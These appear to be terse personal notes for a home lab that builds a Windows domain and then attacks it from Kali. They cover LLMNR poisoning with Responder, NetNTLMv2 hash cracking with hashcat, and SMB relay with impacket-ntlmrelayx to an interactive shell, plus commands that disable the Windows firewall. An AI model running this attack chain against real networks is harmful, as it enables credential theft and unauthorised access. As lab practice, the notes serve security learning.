
Deploying domain,creating user&group,join vm

Set ip

Host only
Off firewall
Join domain
LLMNRpoisoning

sudo apt update


sudo apt install responder hashcat -y

open terminal in kali

responder -I eth0 -dwv

in win 10

win+R

\\network\file

mkdir lopa

cd lopa

nano hash.txt

nano password.txt

hashcat -m 5600 hash.txt password.txt






























SMB



Kali Linux 
Bash
echo "192.168.10.2" > target.txt
cat target.txt
sudo nano /etc/responder/Responder.conf

SMB = Off HTTP = Off HTTPS = Off


Bash
sudo impacket-ntlmrelayx -tf target.txt -smb2support -i

Bash
sudo responder -I eth0 -dw

server 
\\network\file

Kali
nc 127.0.0.1 11000

Plaintext
help
shares

if problem nc 
win10
netsh advfirewall set allprofiles state off

net start lanmanserver

kaLI
nmap -p 445 192.168.10.2




